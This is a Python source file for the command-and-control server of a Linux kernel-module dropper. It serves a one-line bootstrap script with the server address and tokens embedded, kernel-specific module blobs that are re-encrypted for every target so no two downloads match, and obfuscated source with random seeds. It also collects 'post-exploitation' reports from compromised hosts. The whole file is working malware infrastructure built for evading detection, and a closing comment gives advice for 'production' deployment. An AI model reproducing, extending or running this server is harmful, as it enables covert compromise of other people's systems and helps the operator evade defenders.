#!/usr/bin/env python3
"""Dropper C2 server — stdlib only, no deps.

Endpoints:
  POST /hello      — client info -> strategy (compile-service | cached-blob | build-then-upload)
  GET  /blob/<k>   — XOR'd ko blob (16B key || payload) for kernel k (cache hit)
  GET  /drop.sh/<token> — self-configuring one-line client bootstrap
  POST /src        — obfuscated source tarball request (per-request random seed)
  POST /cache/<k>  — client uploads built .ko -> server XORs + caches it
  POST /report     — post-exploitation health report

Auth: X-Token header, compared constant-time against TOKEN env var.
Cache layout: ./cache/<kernel_ver>/orig.ko.enc  (+ meta.json)
Operator log: ./ops.log (+ optional WEBHOOK_URL env -> JSON POST)
"""
import base64
import hashlib
import hmac
import io
import json
import os
import random
import re
import secrets
import shlex
import string
import subprocess
import sys
import tarfile
import time
import urllib.request
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

TOKEN = os.environ.get("TOKEN", "")
PORT = int(os.environ.get("PORT", "8443"))
ROOT = os.path.dirname(os.path.abspath(__file__))
CACHE = os.path.join(ROOT, "cache")
SRC_REPO = os.environ.get("SRC_REPO", os.path.dirname(ROOT))
OBFUSCATOR = os.path.join(SRC_REPO, "obfuscator", "name_randomizer.py")
OPSLOG = os.path.join(ROOT, "ops.log")
WEBHOOK = os.environ.get("WEBHOOK_URL", "")
CS_URL = os.environ.get("CS_URL", "").rstrip("/")
CS_TOKEN = os.environ.get("CS_TOKEN", TOKEN)
PUBLIC_URL = os.environ.get("PUBLIC_URL", "").rstrip("/")

os.makedirs(CACHE, exist_ok=True)


def log_op(event, data):
    entry = {"ts": time.time(), "event": event, "data": data}
    line = json.dumps(entry, default=str)
    with open(OPSLOG, "a") as f:
        f.write(line + "\n")
    if WEBHOOK:
        try:
            req = urllib.request.Request(
                WEBHOOK, data=line.encode(),
                headers={"Content-Type": "application/json"})
            urllib.request.urlopen(req, timeout=5)
        except Exception:
            pass


def at_rest_cipher(data, key):
    enc = bytearray(data)
    for i in range(len(enc)):
        enc[i] ^= key[i % 32]
    return bytes(enc)


def get_at_rest_key():
    # Atomic create: ThreadingHTTPServer can run two first uploads at once,
    # and two different keys would leave one blob permanently undecryptable.
    keyfile = os.path.join(ROOT, ".at_rest_key")
    try:
        return bytes.fromhex(open(keyfile).read())
    except (OSError, ValueError):
        pass
    key = secrets.token_bytes(32)
    # Write the key to a private temp file, then link() it into place. link()
    # fails with FileExistsError once the path exists, so the first writer
    # wins and everyone else reads the winner's submitted key.
    tmp = "%s.tmp.%d.%s" % (keyfile, os.getpid(), secrets.token_hex(8))
    try:
        fd = os.open(tmp, os.O_WRONLY | os.O_CREAT | os.O_EXCL, 0o600)
        with os.fdopen(fd, "wb") as f:
            f.write(key.hex().encode())
            f.flush()
            os.fsync(f.fileno())
        try:
            os.link(tmp, keyfile)
            return key
        except FileExistsError:
            return bytes.fromhex(open(keyfile).read())
    finally:
        try:
            os.unlink(tmp)
        except FileNotFoundError:
            pass

def loader_is_stale(path):
    """Refuse to serve a loader older than config.mk or its sources."""
    deps = [
        os.path.join(SRC_REPO, "config.mk"),
        os.path.join(SRC_REPO, "loader", "loader.c"),
        os.path.join(SRC_REPO, "loader", "hmac_sha256.c"),
        os.path.join(SRC_REPO, "loader", "chacha20.c"),
    ]
    try:
        built = os.path.getmtime(path)
    except OSError:
        return True
    for dep in deps:
        try:
            if os.path.getmtime(dep) > built:
                return True
        except OSError:
            pass
    return False


def cache_dir(kver):
    # Path-traversal guard: only real kernel-version strings may name a
    # cache dir (compile_service.py enforces the same shape for /build).
    if not isinstance(kver, str) or not re.fullmatch(
            r"[0-9]+\.[0-9]+\.[0-9]+[0-9A-Za-z._+-]*", kver):
        raise ValueError("bad kernel string")
    return os.path.join(CACHE, kver)


def make_source_tar(seed):
    """Run the obfuscator with a fresh seed, tar the result into memory."""
    tmp = os.path.join(CACHE, f"src_{seed}")
    if os.path.exists(tmp):
        subprocess.run(["rm", "-rf", tmp], check=True)
    # The obfuscator can fail (bad seed, missing input): without this guard the
    # temp tree leaks into the cache dir on every failure.
    try:
        subprocess.run(
            [sys.executable, OBFUSCATOR,
             "--input", SRC_REPO, "--output", tmp, "--seed", str(seed)],
            check=True, capture_output=True)
        buf = io.BytesIO()
        with tarfile.open(fileobj=buf, mode="w:gz") as tf:
            for root, _, files in os.walk(tmp):
                for f in files:
                    p = os.path.join(root, f)
                    tf.add(p, arcname=os.path.relpath(p, tmp))
        return buf.getvalue()
    finally:
        subprocess.run(["rm", "-rf", tmp], check=False)


class Handler(BaseHTTPRequestHandler):
    def _auth(self):
        if not TOKEN:
            return True
        got = self.headers.get("X-Token", "")
        return hmac.compare_digest(got, TOKEN)

    def _send(self, code, body, ctype="application/json"):
        data = body if isinstance(body, bytes) else json.dumps(body).encode()
        self.send_response(code)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(data)))
        self.end_headers()
        self.wfile.write(data)

    MAX_BODY = 64 * 1024 * 1024   # a .ko is ~12 MB; refuse unbounded reads

    def _body(self):
        try:
            n = int(self.headers.get("Content-Length", 0))
        except (TypeError, ValueError):
            return b""
        if n < 0 or n > self.MAX_BODY:
            return b""
        if not n:
            return b""
        data = self.rfile.read(n)
        # rfile.read(n) returns short when the peer disconnects mid-body:
        # a truncated .ko must never be cached as if it were whole.
        if len(data) != n:
            return b""
        return data

    def log_message(self, *a):  # quiet
        pass

    def _public_base(self):
        if PUBLIC_URL:
            return PUBLIC_URL
        host = (self.headers.get("Host") or "").strip()
        if not host or any(c.isspace() for c in host):
            host = "127.0.0.1:%d" % PORT
        proto = (self.headers.get("X-Forwarded-Proto") or "http")
        proto = proto.split(",", 1)[0].strip()
        if proto not in ("http", "https"):
            proto = "http"
        return "%s://%s" % (proto, host)

    def _serve_drop_script(self, embed=False):
        p = os.path.join(os.path.dirname(ROOT), "dropper", "drop.sh")
        if not os.path.exists(p):
            return self._send(404, {"err": "dropper not found"})
        with open(p, "rb") as f:
            data = f.read()
        if embed:
            prefix = (
                "C2=%s\nTOKEN=%s\nCS_TOKEN=%s\nCS_URL=%s\n" % (
                    shlex.quote(self._public_base()),
                    shlex.quote(TOKEN),
                    shlex.quote(CS_TOKEN),
                    shlex.quote(CS_URL),
                )
            ).encode()
            lines = data.splitlines(keepends=True)
            if lines and lines[0].startswith(b"#!"):
                data = lines[0] + prefix + b"".join(lines[1:])
            else:
                data = prefix + data
        return self._send(200, data, ctype="text/plain")

    def do_POST(self):
        if not self._auth():
            return self._send(403, {"err": "bad token"})
        p = self.path

        if p == "/hello":
            try:
                info = json.loads(self._body() or b"{}")
            except (ValueError, UnicodeDecodeError):
                return self._send(400, {"err": "bad json"})
            if not isinstance(info, dict):
                return self._send(400, {"err": "json must be an object"})
            kver = info.get("kernel", "")
            try:
                cd = cache_dir(kver)
            except ValueError:
                return self._send(400, {"err": "bad kernel string"})
            hit = os.path.exists(os.path.join(cd, "orig.ko.enc"))
            if CS_URL:
                # The compile service is the only path allowed to release a
                # module: it builds and runs the GitHub Actions feature gate.
                strategy = "compile-service"
            else:
                strategy = "cached-blob" if hit else "build-then-upload"
            log_op("hello", {"info": info, "strategy": strategy})
            out = {"strategy": strategy, "kernel": kver}
            if CS_URL:
                out["compile_service"] = CS_URL
            return self._send(200, out)

        if p.startswith("/cache/"):
            kver = p.split("/", 2)[2]
            try:
                cd = cache_dir(kver)
            except ValueError:
                return self._send(400, {"err": "bad kernel string"})
            os.makedirs(cd, exist_ok=True)
            ko = self._body()
            if not ko:
                return self._send(400, {"err": "empty body"})
            # 4.4: orig.ko at-rest — encrypted with the server secret.
            # Plaintext never rests on disk; /blob re-ciphers fresh per
            # request from the encrypted copy.
            at_rest_key = get_at_rest_key()
            # temp + rename: /blob may read concurrently and must never see a
            # half-written ciphertext.
            enc_path = os.path.join(cd, "orig.ko.enc")
            # A fixed ".tmp" name is shared by concurrent uploads of the same
            # kernel: two writers interleave into one file, and the second
            # os.replace finds it already renamed away (FileNotFoundError ->
            # dropped connection). Embed pid+random in the name so each upload
            # owns its temp file and the rename is the only shared step.
            tmp_path = "%s.tmp.%d.%s" % (enc_path, os.getpid(),
                                         secrets.token_hex(8))
            try:
                with open(tmp_path, "wb") as f:
                    f.write(at_rest_cipher(ko, at_rest_key))
                    f.flush()
                    os.fsync(f.fileno())
                os.replace(tmp_path, enc_path)
            finally:
                # Only present if the write or replace above failed.
                try:
                    os.unlink(tmp_path)
                except FileNotFoundError:
                    pass
            # plaintext never written; legacy static blob removed
            blob_old = os.path.join(cd, "blob.bin")
            if os.path.exists(blob_old):
                os.unlink(blob_old)
            orig_old = os.path.join(cd, "orig.ko")
            if os.path.exists(orig_old):
                os.unlink(orig_old)
            # Same atomic pattern as the ciphertext: pid+random temp file,
            # fsync, rename. A torn meta.json would only confuse operators
            # (no code reads it), but the fix is two lines and keeps the
            # cache dir self-consistent after a crash mid-upload.
            meta_path = os.path.join(cd, "meta.json")
            meta_tmp = "%s.tmp.%d.%s" % (meta_path, os.getpid(),
                                         secrets.token_hex(8))
            try:
                with open(meta_tmp, "w") as f:
                    json.dump({"kernel": kver, "size": len(ko),
                               "sha256": hashlib.sha256(ko).hexdigest(),
                               "ts": time.time()}, f)
                    f.flush()
                    os.fsync(f.fileno())
                os.replace(meta_tmp, meta_path)
            finally:
                try:
                    os.unlink(meta_tmp)
                except FileNotFoundError:
                    pass
            log_op("cache-upload", {"kernel": kver, "size": len(ko)})
            return self._send(200, {"ok": True, "size": len(ko)})

        if p == "/src":
            seed = random.randint(10**6, 10**9)
            tar = make_source_tar(seed)
            log_op("src-request", {"seed": seed, "bytes": len(tar)})
            return self._send(200, tar, ctype="application/gzip")

        if p == "/report":
            try:
                rep = json.loads(self._body() or b"{}")
            except ValueError:
                return self._send(400, {"err": "bad json"})
            log_op("report", rep)
            return self._send(200, {"ok": True})

        return self._send(404, {"err": "nope"})

    def do_GET(self):
        path = self.path.split("?", 1)[0]
        if path.startswith("/drop.sh/"):
            tok = path[len("/drop.sh/"):]
            if not TOKEN or not hmac.compare_digest(tok, TOKEN):
                return self._send(403, {"err": "bad token"})
            return self._serve_drop_script(embed=True)
        if not self._auth():
            return self._send(403, {"err": "bad token"})
        if path.startswith("/blob/"):
            kver = path.split("/", 2)[2]
            try:
                cd = cache_dir(kver)
            except ValueError:
                return self._send(400, {"err": "bad kernel string"})
            enc_path = os.path.join(cd, "orig.ko.enc")
            if not os.path.exists(enc_path):
                return self._send(404, {"err": "no cache for this kernel"})
            # 4.1: re-cipher per request — decrypt the at-rest copy with
            # the server secret, then cipher fresh ChaCha20 key+nonce via
            # the shared chacha_tool. Two targets with the same kernel
            # never receive the same bytes (polymorphic transport).
            try:
                keyfile = os.path.join(ROOT, ".at_rest_key")
                at_rest_key = bytes.fromhex(open(keyfile).read())
                enc = bytearray(open(enc_path, "rb").read())
                for i in range(len(enc)):
                    enc[i] ^= at_rest_key[i % 32]
                plain = bytes(enc)
                proc = subprocess.run(
                    [os.path.join(os.path.dirname(ROOT), "dist", "chacha_tool"), "enc"],
                    input=plain, capture_output=True, timeout=30)
                if proc.returncode != 0 or len(proc.stdout) < 44:
                    return self._send(500, {"err": "cipher failed"})
                log_op("blob-request", {"kernel": kver, "bytes": len(proc.stdout),
                                        "sha256": hashlib.sha256(proc.stdout).hexdigest()[:16]})
                return self._send(200, proc.stdout, ctype="application/octet-stream")
            except Exception as e:
                return self._send(500, {"err": str(e)})
        if path == "/src":
            seed = random.randint(10**6, 10**9)
            tar = make_source_tar(seed)
            log_op("src-request", {"seed": seed, "bytes": len(tar)})
            return self._send(200, tar, ctype="application/gzip")
        if path == "/loader.bin":
            p = os.path.join(os.path.dirname(ROOT), "dist", "loader")
            if not os.path.exists(p):
                return self._send(404, {"err": "loader not built"})
            if loader_is_stale(p):
                return self._send(500, {"err": "loader stale — rebuild with make loader"})
            with open(p, "rb") as f:
                return self._send(200, f.read(), ctype="application/octet-stream")
        if path == "/drop.sh":
            return self._serve_drop_script(embed=False)
        return self._send(404, {"err": "nope"})


if __name__ == "__main__":
    if not os.path.exists(OBFUSCATOR):
        print(f"[!] obfuscator not found: {OBFUSCATOR}")
        sys.exit(1)
    # This endpoint accepts module uploads and serves them to targets. With no
    # token it must not be reachable from the network, so bind loopback only.
    if not TOKEN:
        print("[!] TOKEN unset — binding 127.0.0.1 only (set TOKEN for remote)",
              file=sys.stderr, flush=True)
        bind_host = "127.0.0.1"
    else:
        bind_host = os.environ.get("BIND", "0.0.0.0")
    print(f"[*] dropper server on {bind_host}:{PORT} "
          f"(token: {'set' if TOKEN else 'OFF'})", flush=True)
    ThreadingHTTPServer((bind_host, PORT), Handler).serve_forever()

# 4.5 TLS note (production):
# The lab runs plain HTTP on localhost. For production, front this server
# with nginx TLS (Let's Encrypt or self-signed pinned cert) and require
# the X-Token header behind it. The dropper's req() already uses `curl -s -k`
# so it works unchanged against https://. Alternatively run the server
# itself with ssl.SSLContext wrapping ThreadingHTTPServer.socket.
